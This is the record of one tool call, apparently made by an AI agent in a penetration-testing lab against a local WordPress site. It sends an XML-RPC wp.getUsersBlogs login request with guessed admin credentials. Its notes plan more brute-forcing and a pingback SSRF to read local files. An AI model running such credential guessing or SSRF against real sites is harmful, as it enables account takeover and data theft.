# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 发送单个合法XML-RPC请求验证端点是否正常解析并区分认证失败与成功","directly_call_identifier":"xmlrpc_single_valid_auth_check","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"\u003c?xml version=\"1.0\"?\u003e\n\u003cmethodCall\u003e\n  \u003cmethodName\u003ewp.getUsersBlogs\u003c/methodName\u003e\n  \u003cparams\u003e\n    \u003cparam\u003e\u003cvalue\u003ewordpress_admin\u003c/value\u003e\u003c/param\u003e\n    \u003cparam\u003e\u003cvalue\u003eadmin\u003c/value\u003e\u003c/param\u003e\n  \u003c/params\u003e\n\u003c/methodCall\u003e","content-type":"text/xml","keyword":"isAdmin","method":"POST","regexp-match":"isAdmin|blogid|faultCode|403|incorrect","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32799/xmlrpc.php"},"next_movements":[{"id":"extended_wp_brute_or_alt_path","op":"done"},{"content":"修复XML-RPC请求格式后重新爆破或尝试pingback SSRF读取本地文件","id":"xmlrpc_valid_brute_or_pingback","op":"add"}]}
```

